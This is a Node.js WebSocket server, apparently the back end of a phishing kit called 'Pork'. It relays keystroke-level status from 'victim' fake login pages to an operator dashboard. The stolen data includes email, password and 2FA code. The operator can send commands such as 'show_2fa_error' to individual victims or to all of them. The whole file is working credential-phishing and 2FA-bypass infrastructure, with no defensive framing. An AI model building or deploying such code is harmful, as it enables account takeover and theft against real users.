/*
  Pork server — WebSocket relay between dashboards and victim pages.

  Clients connect to the same WebSocket endpoint and identify themselves
  with ?role=dashboard or ?role=victim.
    - Victims also pass ?sid=<their-persisted-session-id>. The server
      uses that id as the victim id. If the same sid reconnects (page
      refresh, tab close + reopen), the old WS is replaced in place and
      the dashboard sees a "victim_rejoined" update — no flicker in the
      victim list, and the last known status is preserved.
    - Victims without a sid get a server-assigned id (legacy fallback).

  Dashboard → server → victim:
    { type:"command", targetId:"V-ABC", action:"show_2fa_error", args:{} }
    targetId "*" broadcasts to every connected victim.

  Victim → server → dashboards:
    { type:"status", status:{...} }          // live field values + screen
    { type:"event",  event:"...", data:{} }  // every discrete user action
*/

const http    = require('http');
const path    = require('path');
const express = require('express');
const { WebSocketServer } = require('ws');

const app = express();
app.use(express.static(path.join(__dirname, 'public')));
app.get('/dashboard', (_req, res) => res.sendFile(path.join(__dirname, 'public', 'dashboard.html')));

const server = http.createServer(app);
const wss    = new WebSocketServer({ server });

const victims        = new Map();  // id -> { ws, status, joinedAt, lastSeen }
const victimHistory  = new Map();  // id -> { status, joinedAt, lastSeen }  (last-known of disconnected victims)
const dashboards     = new Set();
let assignedCounter  = 0;

function makeAssignedId() {
  assignedCounter++;
  return 'V-' + assignedCounter.toString(36).toUpperCase().padStart(3, '0');
}

function sendJSON(ws, obj) {
  if (ws.readyState === 1) ws.send(JSON.stringify(obj));
}
function broadcastToDashboards(obj) {
  const data = JSON.stringify(obj);
  for (const d of dashboards) if (d.readyState === 1) d.send(data);
}
function listVictims() {
  return Array.from(victims.entries()).map(([id, v]) => ({
    id, status: v.status, joinedAt: v.joinedAt,
  }));
}

wss.on('connection', (ws, req) => {
  const url  = new URL(req.url || '/', 'http://x');
  const role = url.searchParams.get('role') || 'victim';

  // ------------------------------------------------------------
  // Dashboard client
  // ------------------------------------------------------------
  if (role === 'dashboard') {
    dashboards.add(ws);
    sendJSON(ws, { type: 'victims', victims: listVictims() });
    ws.on('message', (data) => {
      let msg = null;
      try { msg = JSON.parse(data.toString()); } catch (_) { return; }
      if (msg && msg.type === 'command') {
        const targets = msg.targetId === '*' ? Array.from(victims.keys()) : [msg.targetId];
        for (const id of targets) {
          const v = victims.get(id);
          if (v) sendJSON(v.ws, { type: 'command', action: msg.action, args: msg.args || {} });
        }
      }
    });
    ws.on('close', () => dashboards.delete(ws));
    return;
  }

  // ------------------------------------------------------------
  // Victim client
  // ------------------------------------------------------------
  const providedSid = url.searchParams.get('sid');
  const id          = providedSid || makeAssignedId();
  const now         = Date.now();

  // If an active connection with this id exists, replace it
  const existing = victims.get(id);
  if (existing && existing.ws !== ws) {
    try { existing.ws.close(4000, 'replaced by newer connection'); } catch (_) {}
  }

  // Did we see this sid before (currently connected OR in history)?
  const past       = victimHistory.get(id);
  const isReconnect = !!(existing || past);
  const prior      = existing || past;

  const victim = {
    ws,
    joinedAt: prior ? prior.joinedAt : now,
    lastSeen: now,
    status: prior ? prior.status : {
      screen: 'credentials', email: '', hasPassword: false, password: '',
      code: '', remember: false,
    },
  };
  victims.set(id, victim);
  victimHistory.delete(id); // active again — drop the history slot

  sendJSON(ws, { type: 'hello', id, isReconnect });
  broadcastToDashboards({
    type: isReconnect ? 'victim_rejoined' : 'victim_joined',
    id, status: victim.status, joinedAt: victim.joinedAt,
  });

  ws.on('message', (data) => {
    let msg = null;
    try { msg = JSON.parse(data.toString()); } catch (_) { return; }
    if (!msg) return;
    if (msg.type === 'status' && msg.status) {
      victim.status   = { ...victim.status, ...msg.status };
      victim.lastSeen = Date.now();
      broadcastToDashboards({ type: 'victim_status', id, status: victim.status });
    } else if (msg.type === 'event') {
      victim.lastSeen = Date.now();
      broadcastToDashboards({
        type: 'victim_event', id,
        event: msg.event, data: msg.data || {},
        at: msg.at || Date.now(),
      });
    }
  });

  ws.on('close', () => {
    const v = victims.get(id);
    if (v && v.ws === ws) {
      // move to history so a later reconnect resumes with the same state
      victimHistory.set(id, { status: v.status, joinedAt: v.joinedAt, lastSeen: Date.now() });
      victims.delete(id);
      broadcastToDashboards({ type: 'victim_left', id });
    }
  });
});

// Trim history so it doesn't grow forever (keep for 24h)
setInterval(() => {
  const cutoff = Date.now() - 24 * 60 * 60 * 1000;
  for (const [id, h] of victimHistory) {
    if (h.lastSeen < cutoff) victimHistory.delete(id);
  }
}, 60 * 60 * 1000);

const PORT = process.env.PORT || 8080;
server.listen(PORT, () => {
  console.log(`pork-server listening on http://localhost:${PORT}`);
  console.log(`  victim page: http://localhost:${PORT}/pork-login-2fa.html  (drop your HTML into public/)`);
  console.log(`  dashboard:   http://localhost:${PORT}/dashboard`);
});